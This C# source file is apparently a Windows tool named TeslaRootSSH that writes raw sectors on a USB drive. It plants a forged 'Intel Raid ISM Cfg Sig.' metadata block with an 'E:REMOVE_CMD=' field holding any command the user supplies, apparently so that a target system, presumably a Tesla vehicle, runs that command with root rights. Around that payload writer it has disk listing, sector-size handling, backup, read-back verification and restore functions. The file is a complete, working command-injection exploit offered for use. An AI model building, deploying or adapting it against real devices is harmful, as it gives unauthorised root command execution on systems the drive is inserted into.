using System;
using System.Collections.Generic;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.Json;

namespace TeslaRootSSH;

public sealed class DiskInfo
{
    public int Index { get; set; }
    public string Model { get; set; } = "";
    public long Size { get; set; }
    public string Interface { get; set; } = "";
    public string Media { get; set; } = "";
    public long Sectors => Size / 512;
    public long Lba => Sectors - 2;
    public bool Removable => Media.Contains("Removable", StringComparison.OrdinalIgnoreCase)
                             || Interface.Contains("USB", StringComparison.OrdinalIgnoreCase);
    public string Label => $"PhysicalDrive{Index} | {Model} | {Size / 1e9:F1} GB | {Sectors} 扇区";
}

public static class UsbDisk
{
    private const string Sig = "Intel Raid ISM Cfg Sig. ";
    public const int PayloadLen = 512;

    public static byte[] BuildPayload(string cmd)
    {
        var payload = Encoding.UTF8.GetBytes(Sig + "\nE:REMOVE_CMD=" + cmd + "\n");
        if (payload.Length > PayloadLen) throw new ArgumentException("命令过长");
        var buf = new byte[PayloadLen];
        Array.Copy(payload, buf, payload.Length);
        return buf;
    }

    // 枚举物理磁盘（PowerShell Win32_DiskDrive -> JSON）
    public static List<DiskInfo> List()
    {
        var list = new List<DiskInfo>();
        string ps = "Get-CimInstance Win32_DiskDrive | Select-Object Index,Model,Size,InterfaceType,MediaType | ConvertTo-Json -Compress";
        string o;
        try
        {
            var psi = new System.Diagnostics.ProcessStartInfo
            {
                FileName = "powershell.exe",
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                UseShellExecute = false,
                CreateNoWindow = true,
                StandardOutputEncoding = Encoding.UTF8,
                StandardErrorEncoding = Encoding.UTF8
            };
            psi.ArgumentList.Add("-NoProfile");
            psi.ArgumentList.Add("-Command");
            psi.ArgumentList.Add(ps);
            using var p = System.Diagnostics.Process.Start(psi)!;
            o = p.StandardOutput.ReadToEnd();
            p.StandardError.ReadToEnd();
            if (!p.WaitForExit(20000)) { try { p.Kill(true); } catch { } return list; }
        }
        catch { return list; }
        if (string.IsNullOrWhiteSpace(o)) return list;
        o = o.Trim();
        try
        {
            if (o.StartsWith("["))
            {
                using var doc = JsonDocument.Parse(o);
                foreach (var e in doc.RootElement.EnumerateArray()) list.Add(Parse(e));
            }
            else
            {
                using var doc = JsonDocument.Parse(o);
                list.Add(Parse(doc.RootElement));
            }
        }
        catch { }
        return list;
    }

    private static DiskInfo Parse(JsonElement e)
    {
        long size = 0;
        if (e.TryGetProperty("Size", out var s))
        {
            if (s.ValueKind == JsonValueKind.Number) size = s.GetInt64();
            else long.TryParse(s.ToString(), out size);
        }
        return new DiskInfo
        {
            Index = e.TryGetProperty("Index", out var i) ? i.GetInt32() : 0,
            Model = e.TryGetProperty("Model", out var m) ? (m.GetString() ?? "").Trim() : "",
            Size = size,
            Interface = e.TryGetProperty("InterfaceType", out var it) ? (it.GetString() ?? "") : "",
            Media = e.TryGetProperty("MediaType", out var mt) ? (mt.GetString() ?? "") : ""
        };
    }

    // ── Win32 ──
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern IntPtr CreateFileW(string name, uint access, uint share, IntPtr sec, uint disp, uint flags, IntPtr tmpl);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool ReadFile(IntPtr h, byte[] buf, uint n, out uint read, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool WriteFile(IntPtr h, byte[] buf, uint n, out uint written, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool SetFilePointerEx(IntPtr h, long dist, out long newptr, uint method);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool DeviceIoControl(IntPtr h, uint code, IntPtr inb, uint inl, out long outb, uint outl, out uint ret, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError = true, EntryPoint = "DeviceIoControl")]
    private static extern bool DeviceIoControlRaw(IntPtr h, uint code, IntPtr inb, uint inl, IntPtr outb, uint outl, out uint ret, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool FlushFileBuffers(IntPtr h);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool CloseHandle(IntPtr h);

    private const uint GENERIC_READ = 0x80000000, GENERIC_WRITE = 0x40000000;
    private const uint FILE_SHARE_READ = 1, FILE_SHARE_WRITE = 2;
    private const uint OPEN_EXISTING = 3;
    private const uint FILE_FLAG_WRITE_THROUGH = 0x80000000;
    private const uint IOCTL_DISK_GET_LENGTH_INFO = 0x0007405C;
    private const uint IOCTL_DISK_GET_DRIVE_GEOMETRY_EX = 0x000700A0;
    private const uint FILE_BEGIN = 0;

    private static string Dev(int index) => @"\\.\PhysicalDrive" + index;

    private static long DiskLength(IntPtr h)
    {
        if (DeviceIoControl(h, IOCTL_DISK_GET_LENGTH_INFO, IntPtr.Zero, 0, out long len, 8, out _, IntPtr.Zero))
            return len;
        return 0;
    }

    // 真实逻辑扇区大小（512 / 4096 …）。4Kn 盘上按 512 读写会直接 ERROR_INVALID_PARAMETER
    private static long QueryBytesPerSector(IntPtr h)
    {
        IntPtr buf = Marshal.AllocHGlobal(1024);
        try
        {
            if (DeviceIoControlRaw(h, IOCTL_DISK_GET_DRIVE_GEOMETRY_EX, IntPtr.Zero, 0, buf, 1024, out _, IntPtr.Zero))
            {
                // DISK_GEOMETRY_EX：LARGE_INTEGER Cylinders(0..7) / uint MediaType(8) /
                // uint TracksPerCylinder(12) / uint SectorsPerTrack(16) / uint BytesPerSector(20)
                uint bps = (uint)Marshal.ReadInt32(buf, 20);
                if (bps >= 512 && bps <= 65536 && (bps & (bps - 1)) == 0) return bps;
            }
        }
        finally { Marshal.FreeHGlobal(buf); }
        return 512;
    }

    // 载荷落点：保持原有语义（总扇区(512) - 2 的那个 512 字节区间），再对齐到真实扇区边界
    private static long PayloadOffset(long len) => (len / 512 - 2) * 512;

    private static string Win32Text(int e) => e switch
    {
        5 => "拒绝访问（需以管理员身份运行）",
        19 => "U 盘写保护（物理锁开关打开，或卷被挂成只读）",
        21 => "设备未就绪（U 盘被拔出或未被识别）",
        23 => "数据校验错误（U 盘有坏块）",
        32 => "设备被占用（关掉资源管理器里该 U 盘窗口或杀毒软件后重试）",
        87 => "参数错误（扇区大小不匹配，多半是 4Kn 盘）",
        1117 => "设备 I/O 错误（U 盘可能损坏）",
        121 => "信号灯超时（设备无响应）",
        _ => "Win32 错误码 " + e
    };

    public sealed class OpResult
    {
        public bool Ok;
        public string Msg = "";
        public long Lba;
        public string Backup = "";
        public byte[]? Sector;          // 载荷所在的那 512 字节
        public long BytesPerSector = 512;
        public long DiskLength;
        public int Win32;
    }

    private static bool ReadAt(IntPtr h, long off, long bs, byte[] buf, out int err)
    {
        if (!SetFilePointerEx(h, off, out _, FILE_BEGIN)) { err = Marshal.GetLastWin32Error(); return false; }
        if (!ReadFile(h, buf, (uint)bs, out uint rd, IntPtr.Zero) || rd != bs)
        {
            err = Marshal.GetLastWin32Error();
            if (err == 0) err = -1;
            return false;
        }
        err = 0; return true;
    }

    private static bool WriteAt(IntPtr h, long off, long bs, byte[] buf, out int err)
    {
        if (!SetFilePointerEx(h, off, out _, FILE_BEGIN)) { err = Marshal.GetLastWin32Error(); return false; }
        if (!WriteFile(h, buf, (uint)bs, out uint wr, IntPtr.Zero) || wr != bs)
        {
            err = Marshal.GetLastWin32Error();
            if (err == 0) err = -1;
            return false;
        }
        if (!FlushFileBuffers(h)) { err = Marshal.GetLastWin32Error(); return false; }
        err = 0; return true;
    }

    // 读出载荷所在的整个逻辑扇区，返回其中的 512 字节载荷区
    private static bool ReadPayloadRegion(IntPtr h, long sectorOff, long bs, int inSector, out byte[] payload, out int err)
    {
        var buf = new byte[bs];
        if (!ReadAt(h, sectorOff, bs, buf, out err)) { payload = Array.Empty<byte>(); return false; }
        payload = new byte[PayloadLen];
        Array.Copy(buf, inSector, payload, 0, PayloadLen);
        return true;
    }

    // 轻量几何探测：只读设备长度与逻辑扇区大小，用于界面显示真实 LBA（WMI 的 Size 未必准）
    public static bool TryGeometry(int index, out long diskLength, out long bytesPerSector, out long lba, out string err)
    {
        diskLength = 0; bytesPerSector = 0; lba = 0; err = "";
        var h = CreateFileW(Dev(index), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);
        if (h == new IntPtr(-1)) { err = Win32Text(Marshal.GetLastWin32Error()); return false; }
        try
        {
            long len = DiskLength(h);
            if (len <= 0) { err = "读不到磁盘大小"; return false; }
            long bs = QueryBytesPerSector(h);
            diskLength = len; bytesPerSector = bs;
            lba = PayloadOffset(len) / bs;
            return true;
        }
        finally { CloseHandle(h); }
    }

    public static OpResult Inspect(int index)
    {
        var r = new OpResult();
        var h = CreateFileW(Dev(index), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);
        if (h == new IntPtr(-1)) { r.Win32 = Marshal.GetLastWin32Error(); r.Msg = "打不开磁盘：" + Win32Text(r.Win32); return r; }
        try
        {
            long len = DiskLength(h);
            if (len <= 0) { r.Msg = "读不到磁盘大小"; return r; }
            long bs = QueryBytesPerSector(h);
            long off = PayloadOffset(len);
            long sectorOff = off / bs * bs;
            int inSector = (int)(off - sectorOff);

            r.Lba = sectorOff / bs; r.BytesPerSector = bs; r.DiskLength = len;
            if (!ReadPayloadRegion(h, sectorOff, bs, inSector, out var sector, out int e))
            {
                r.Win32 = e;
                r.Msg = "读扇区失败：" + Win32Text(e);
                return r;
            }
            r.Sector = sector;
            var txt = Encoding.UTF8.GetString(sector);
            r.Ok = true;
            r.Msg = txt.Contains("E:REMOVE_CMD=") ? "本盘已含触发命令" : "本盘末区为空/非触发盘";
            return r;
        }
        finally { CloseHandle(h); }
    }

    public static OpResult Write(int index, string cmd, bool allowSystem = false)
    {
        var r = new OpResult();
        if (index == 0 && !allowSystem) { r.Msg = "拒绝写磁盘 0（系统盘）。请插入 U 盘后重选。"; return r; }

        long sectorOff, bs;
        int inSector;
        string bname;

        var h = CreateFileW(Dev(index), GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                            IntPtr.Zero, OPEN_EXISTING, FILE_FLAG_WRITE_THROUGH, IntPtr.Zero);
        if (h == new IntPtr(-1)) { r.Win32 = Marshal.GetLastWin32Error(); r.Msg = "打不开磁盘：" + Win32Text(r.Win32); return r; }
        try
        {
            long len = DiskLength(h);
            if (len <= 0) { r.Msg = "读不到磁盘大小"; return r; }
            bs = QueryBytesPerSector(h);
            long off = PayloadOffset(len);
            sectorOff = off / bs * bs;
            inSector = (int)(off - sectorOff);
            r.Lba = sectorOff / bs; r.BytesPerSector = bs; r.DiskLength = len;

            // 1) 读回整个扇区（4Kn 盘也要整块读写）
            var buf = new byte[bs];
            if (!ReadAt(h, sectorOff, bs, buf, out int e))
            {
                r.Win32 = e;
                r.Msg = "读原扇区失败：" + Win32Text(e);
                return r;
            }

            // 2) 备份原扇区
            var bdir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "TeslaRootSSH", "backups");
            Directory.CreateDirectory(bdir);
            bname = $"PhysicalDrive{index}_LBA{r.Lba}_{DateTime.Now:yyyyMMdd_HHmmss}.bak";
            try { File.WriteAllBytes(Path.Combine(bdir, bname), buf); } catch { bname = ""; }

            // 3) 改尾部 512 字节，整块写回
            var payload = BuildPayload(cmd);
            Array.Copy(payload, 0, buf, inSector, PayloadLen);
            if (!WriteAt(h, sectorOff, bs, buf, out e))
            {
                r.Win32 = e;
                r.Msg = "写扇区失败：" + Win32Text(e);
                return r;
            }
        }
        finally { CloseHandle(h); }

        // 4) 关掉句柄重新打开做校验，绕开写缓存
        var hv = CreateFileW(Dev(index), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);
        if (hv == new IntPtr(-1))
        {
            r.Win32 = Marshal.GetLastWin32Error();
            r.Msg = "写入已提交，但重新打开校验失败：" + Win32Text(r.Win32);
            return r;
        }
        try
        {
            if (!ReadPayloadRegion(hv, sectorOff, bs, inSector, out var back, out int e))
            {
                r.Win32 = e;
                r.Msg = "写入已提交，但回读失败：" + Win32Text(e);
                return r;
            }
            var expected = BuildPayload(cmd);
            int diff = -1;
            for (int i = 0; i < PayloadLen; i++) if (back[i] != expected[i]) { diff = i; break; }
            if (diff >= 0)
            {
                r.Msg = $"回读校验失败：第 {diff} 字节不一致（读出 0x{back[diff]:X2}，应为 0x{expected[diff]:X2}）。" +
                        "多为 U 盘容量虚标或末尾区块不可写，换一个 U 盘再试。";
                return r;
            }
            r.Ok = true; r.Backup = bname;
            r.Msg = $"成功：只写末 512 字节（LBA {r.Lba}，{bs} 字节扇区），未清空 U 盘。";
            return r;
        }
        finally { CloseHandle(hv); }
    }

    public static OpResult Restore(int index)
    {
        var r = new OpResult();
        var bdir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "TeslaRootSSH", "backups");
        var files = Directory.Exists(bdir) ? Directory.GetFiles(bdir, $"PhysicalDrive{index}_LBA*.bak") : Array.Empty<string>();
        if (files.Length == 0) { r.Msg = "没有该盘的扇区备份"; return r; }
        Array.Sort(files);
        var data = File.ReadAllBytes(files[^1]);

        var h = CreateFileW(Dev(index), GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                            IntPtr.Zero, OPEN_EXISTING, FILE_FLAG_WRITE_THROUGH, IntPtr.Zero);
        if (h == new IntPtr(-1)) { r.Win32 = Marshal.GetLastWin32Error(); r.Msg = "打不开磁盘：" + Win32Text(r.Win32); return r; }
        try
        {
            long len = DiskLength(h);
            if (len <= 0) { r.Msg = "读不到磁盘大小"; return r; }
            long bs = QueryBytesPerSector(h);
            long off = PayloadOffset(len);
            long sectorOff = off / bs * bs;
            int inSector = (int)(off - sectorOff);
            r.Lba = sectorOff / bs; r.BytesPerSector = bs; r.DiskLength = len;

            // 旧备份可能只有 512 字节（早期版本），也可能整个扇区
            var buf = new byte[bs];
            if (data.Length == bs) Array.Copy(data, buf, (int)bs);
            else if (data.Length == PayloadLen)
            {
                if (!ReadAt(h, sectorOff, bs, buf, out int e0)) { r.Win32 = e0; r.Msg = "读扇区失败：" + Win32Text(e0); return r; }
                Array.Copy(data, 0, buf, inSector, PayloadLen);
            }
            else { r.Msg = $"备份文件长度异常（{data.Length} 字节）"; return r; }

            if (!WriteAt(h, sectorOff, bs, buf, out int e))
            {
                r.Win32 = e;
                r.Msg = "恢复失败：" + Win32Text(e);
                return r;
            }
            r.Ok = true;
            r.Msg = "已恢复原扇区：" + Path.GetFileName(files[^1]);
            return r;
        }
        finally { CloseHandle(h); }
    }
}
